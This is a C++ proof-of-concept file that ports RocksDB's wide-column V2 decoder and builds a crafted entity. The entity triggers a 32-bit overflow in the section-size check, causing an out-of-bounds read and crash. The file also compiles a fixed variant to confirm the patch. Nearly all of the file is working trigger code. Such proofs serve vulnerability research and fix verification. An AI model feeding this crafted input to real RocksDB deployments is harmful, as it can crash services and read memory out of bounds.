// RocksWrap — RocksDB wide-column V2 decoder integer-overflow -> OOB read (0-day)
//
// This is a FAITHFUL, self-contained port of the vulnerable code path in
// RocksDB 11.14.0 (the latest release at the time of writing):
//
//   db/wide/wide_column_serialization.cc
//     WideColumnSerialization::DeserializeV2Impl()
//
// It is NOT a re-implementation of the bug; the vulnerable lines are copied
// verbatim from tag v11.14.0 and are the ONLY difference between the two
// compile variants:
//
//   VULNERABLE (v11.14.0, line 379-380):
//       const size_t metadata_size =
//           name_sizes_bytes + value_sizes_bytes + names_bytes;
//
//   FIXED (commit c81f7fe, line 392):
//       const uint64_t metadata_size =
//           uint64_t{name_sizes_bytes} + value_sizes_bytes + names_bytes;
//
// The three `uint32_t` section sizes are added in 32-bit arithmetic in the
// vulnerable build, so a corrupt entity whose real sum exceeds UINT32_MAX
// wraps to a tiny value, passes the "sections fit" check, and makes the
// decoder build section pointers ~4 GiB past the end of the input and then
// dereference them -> out-of-bounds read -> SIGSEGV.
//
// Build/run via `bash run.sh`.  Compile the two variants manually with:
//   zig cc -O0 -o poc_vuln poc.cc
//   zig cc -O0 -DFIXED -o poc_fixed poc.cc
//
//   ./poc_vuln   -> SIGSEGV (exit 139)  — the OOB read
//   ./poc_fixed  -> "Corruption: Error decoding wide column sections" (exit 0)

#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <string>
#include <vector>

// ---------------------------------------------------------------------------
// Minimal faithful ports of the RocksDB primitives this code path depends on.
// ---------------------------------------------------------------------------

// rocksdb/slice.h
struct Slice {
  const char* data_;
  size_t size_;
  Slice() : data_(nullptr), size_(0) {}
  Slice(const char* d, size_t s) : data_(d), size_(s) {}
  explicit Slice(const std::string& s) : data_(s.data()), size_(s.size()) {}
  const char* data() const { return data_; }
  size_t size() const { return size_; }
  void remove_prefix(size_t n) { data_ += n; size_ -= n; }
};

// rocksdb/status.h (minimal subset)
struct Status {
  bool ok_;
  const char* msg_;
  static Status OK() { return {true, nullptr}; }
  static Status Corruption(const char* m) { return {false, m}; }
  bool ok() const { return ok_; }
  const char* msg() const { return msg_; }
};

// db/wide/wide_column_serialization.h
static constexpr uint32_t kVersion1 = 1;
static constexpr uint32_t kVersion2 = 2;
static constexpr uint8_t kTypeValue = 0x01;
static constexpr uint8_t kTypeBlobIndex = 0x11;

// util/coding.h — GetVarint32Ptr / GetVarint32PtrFallback (verbatim logic)
inline const char* GetVarint32PtrFallback(const char* p, const char* limit,
                                          uint32_t* value) {
  uint32_t result = 0;
  for (uint32_t shift = 0; shift <= 28 && p < limit; shift += 7) {
    uint32_t byte = *(reinterpret_cast<const unsigned char*>(p));
    p++;
    if (byte & 128) {
      result |= ((byte & 127) << shift);
    } else {
      result |= (byte << shift);
      *value = result;
      return reinterpret_cast<const char*>(p);
    }
  }
  return nullptr;
}

inline const char* GetVarint32Ptr(const char* p, const char* limit,
                                  uint32_t* value) {
  if (p < limit) {
    uint32_t result = *(reinterpret_cast<const unsigned char*>(p));
    if ((result & 128) == 0) {
      *value = result;
      return p + 1;
    }
  }
  return GetVarint32PtrFallback(p, limit, value);
}

inline bool GetVarint32(Slice* input, uint32_t* value) {
  const char* p = input->data();
  const char* limit = p + input->size();
  const char* q = GetVarint32Ptr(p, limit, value);
  if (q == nullptr) {
    return false;
  }
  *input = Slice(q, static_cast<size_t>(limit - q));
  return true;
}

// util/coding.h — EncodeVarint32 (verbatim logic), used only to *build* the
// crafted entity, so the trigger bytes are exact.
inline void EncodeVarint32(std::string* dst, uint32_t v) {
  char buf[5];
  char* ptr = buf;
  static const int B = 128;
  if (v < (1u << 7)) {
    *(ptr++) = static_cast<char>(v);
  } else if (v < (1u << 14)) {
    *(ptr++) = static_cast<char>(v | B);
    *(ptr++) = static_cast<char>(v >> 7);
  } else if (v < (1u << 21)) {
    *(ptr++) = static_cast<char>(v | B);
    *(ptr++) = static_cast<char>((v >> 7) | B);
    *(ptr++) = static_cast<char>(v >> 14);
  } else if (v < (1u << 28)) {
    *(ptr++) = static_cast<char>(v | B);
    *(ptr++) = static_cast<char>((v >> 7) | B);
    *(ptr++) = static_cast<char>((v >> 14) | B);
    *(ptr++) = static_cast<char>(v >> 21);
  } else {
    *(ptr++) = static_cast<char>(v | B);
    *(ptr++) = static_cast<char>((v >> 7) | B);
    *(ptr++) = static_cast<char>((v >> 14) | B);
    *(ptr++) = static_cast<char>((v >> 21) | B);
    *(ptr++) = static_cast<char>(v >> 28);
  }
  dst->append(buf, ptr - buf);
}

inline bool IsValidColumnValueType(uint8_t t) {
  return t == kTypeValue || t == kTypeBlobIndex;
}

// db/wide/wide_column_serialization.cc — WideColumnsHelper::ValidateColumnOrder
// is only called when a previous column exists; the crafted entity crashes on
// the first column, so a faithful "always-ok" stub is sufficient here.
struct WideColumn {
  Slice name_;
  Slice value_;
};
inline Status ValidateColumnOrder(const Slice&, const Slice&) {
  return Status::OK();
}

// ---------------------------------------------------------------------------
// WideColumnSerialization::DeserializeV2Impl  (verbatim from v11.14.0)
// ---------------------------------------------------------------------------
static Status DeserializeV2Impl(Slice& input, uint32_t num_columns,
                                std::vector<WideColumn>& columns,
                                std::vector<uint8_t>& column_types) {
  // Section 2: SKIP INFO (3 varints)
  uint32_t name_sizes_bytes = 0;
  uint32_t value_sizes_bytes = 0;
  uint32_t names_bytes = 0;
  if (!GetVarint32(&input, &name_sizes_bytes)) {
    return Status::Corruption("Error decoding wide column name sizes bytes");
  }
  if (!GetVarint32(&input, &value_sizes_bytes)) {
    return Status::Corruption("Error decoding wide column value sizes bytes");
  }
  if (!GetVarint32(&input, &names_bytes)) {
    return Status::Corruption("Error decoding wide column names bytes");
  }

  // Section 3: COLUMN TYPES (N bytes, each is a ValueType)
  if (input.size() < num_columns) {
    return Status::Corruption("Error decoding wide column types");
  }
  column_types.resize(num_columns);
  for (uint32_t i = 0; i < num_columns; ++i) {
    column_types[i] = static_cast<uint8_t>(input.data()[i]);
    if (!IsValidColumnValueType(column_types[i])) {
      return Status::Corruption("Unsupported wide column ValueType");
    }
  }
  input.remove_prefix(num_columns);

  // Validate that sections 4-6 fit in the remaining input.
  //  * VULNERABLE: the three uint32 sizes are added in 32-bit arithmetic and
  //    only then widened to size_t -> the sum can wrap and pass this check.
  //  * FIXED: the addition is performed in uint64_t -> no wrap.
#ifdef FIXED
  const uint64_t metadata_size =
      uint64_t{name_sizes_bytes} + value_sizes_bytes + names_bytes;
#else
  const size_t metadata_size =
      name_sizes_bytes + value_sizes_bytes + names_bytes;
#endif
  if (input.size() < metadata_size) {
    return Status::Corruption("Error decoding wide column sections");
  }

  // Set up 4 pointers into sections 4-7 for single-loop parsing.
  // Skip info gives us exact boundaries for each section.
  const char* s4 = input.data();  // section 4: name sizes
  const char* s4_limit = s4 + name_sizes_bytes;
  const char* s5 = s4_limit;  // section 5: value sizes
  const char* s5_limit = s5 + value_sizes_bytes;
  const char* s6 = s5_limit;          // section 6: names
  const char* s7 = s6 + names_bytes;  // section 7: values
  const char* input_end = input.data() + input.size();

  columns.reserve(num_columns);
  size_t name_pos = 0;
  size_t value_pos = 0;

  for (uint32_t i = 0; i < num_columns; ++i) {
    // Decode name size from section 4
    uint32_t ns = 0;
    const char* s4_next = GetVarint32Ptr(s4, s4_limit, &ns);
    if (s4_next == nullptr) {
      return Status::Corruption("Error decoding wide column name size");
    }
    s4 = s4_next;

    // Decode value size from section 5.
    // With the wrapped metadata_size, s5 == s4 + name_sizes_bytes points ~4 GiB
    // past the end of `input`.  GetVarint32Ptr dereferences it here.
    uint32_t vs = 0;
    const char* s5_next = GetVarint32Ptr(s5, s5_limit, &vs);  // <-- OOB READ
    if (s5_next == nullptr) {
      return Status::Corruption("Error decoding wide column value size");
    }
    s5 = s5_next;

    // Read name from section 6
    if (name_pos + ns > names_bytes) {
      return Status::Corruption("Error decoding wide column name");
    }
    Slice name(s6 + name_pos, ns);

    if (!columns.empty()) {
      if (Status so = ValidateColumnOrder(columns.back().name_, name);
          !so.ok()) {
        return so;
      }
    }

    // Read value from section 7
    if (s7 + value_pos + vs > input_end) {
      return Status::Corruption("Error decoding wide column value payload");
    }

    columns.emplace_back(WideColumn{name, Slice(s7 + value_pos, vs)});
    name_pos += ns;
    value_pos += vs;
  }

  const size_t total_values_bytes = static_cast<size_t>(input_end - s7);
  if (s4 != s4_limit || s5 != s5_limit || name_pos != names_bytes ||
      value_pos != total_values_bytes) {
    return Status::Corruption("Wide column section size mismatch");
  }

  return Status::OK();
}

// ---------------------------------------------------------------------------
// WideColumnSerialization::Deserialize  (dispatch, verbatim from v11.14.0)
// ---------------------------------------------------------------------------
static Status Deserialize(const Slice& entity, std::vector<WideColumn>& columns) {
  Slice input = entity;
  uint32_t version = 0;
  if (!GetVarint32(&input, &version)) {
    return Status::Corruption("Error decoding wide column version");
  }
  if (version > kVersion2) {
    return Status::Corruption("Corrupt or unsupported wide column version");
  }
  uint32_t num_columns = 0;
  if (!GetVarint32(&input, &num_columns)) {
    return Status::Corruption("Error decoding number of wide columns");
  }
  if (version < kVersion2) {
    // V1 path omitted from this PoC; the crafted entity uses V2.
    return Status::Corruption("V1 not exercised in this PoC");
  }
  std::vector<uint8_t> column_types;
  return DeserializeV2Impl(input, num_columns, columns, column_types);
}

int main() {
  // Craft the corrupt V2 entity from the fix commit's own description:
  //   name_sizes_bytes = 0xFFFFFFF0
  //   value_sizes_bytes = 0x11
  //   names_bytes = 0
  //   -> real sum = 2^32 + 1, uint32 sum wraps to 1.
  //
  // Layout: version(2) num_columns(1) name_sizes(0xFFFFFFF0)
  //         value_sizes(0x11) names(0) [column type = kTypeValue]
  //         [section 4: one name-size varint = 1]
  std::string entity;
  EncodeVarint32(&entity, kVersion2);              // version = 2
  EncodeVarint32(&entity, 1);                       // num_columns = 1
  EncodeVarint32(&entity, 0xFFFFFFF0u);             // name_sizes_bytes
  EncodeVarint32(&entity, 0x11u);                   // value_sizes_bytes
  EncodeVarint32(&entity, 0);                       // names_bytes
  entity.push_back(static_cast<char>(kTypeValue));  // column type
  EncodeVarint32(&entity, 1);                       // section 4: name size = 1

  std::printf("[*] RocksWrap: decoding a corrupt V2 wide-column entity "
              "(name_sizes=0xFFFFFFF0, value_sizes=0x11, names=0; "
              "real sum 2^32+1, 32-bit sum wraps to 1)\n");
  std::printf("[*] entity bytes (%zu):", entity.size());
  for (unsigned char c : entity) std::printf(" %02x", c);
  std::printf("\n");
  std::fflush(stdout);  // make the trace visible even when stdout is piped

  std::vector<WideColumn> columns;
  Status s = Deserialize(Slice(entity), columns);

  // The vulnerable build never reaches this line (SIGSEGV in the OOB read).
  // The fixed build returns Corruption here.
  if (!s.ok()) {
    std::printf("[+] decoder REJECTED the corrupt entity: %s\n", s.msg());
    std::printf("[+] FIX CONFIRMED: no out-of-bounds read occurred.\n");
    return 0;
  }
  std::printf("[!] decoder accepted the corrupt entity (should not happen)\n");
  return 2;
}
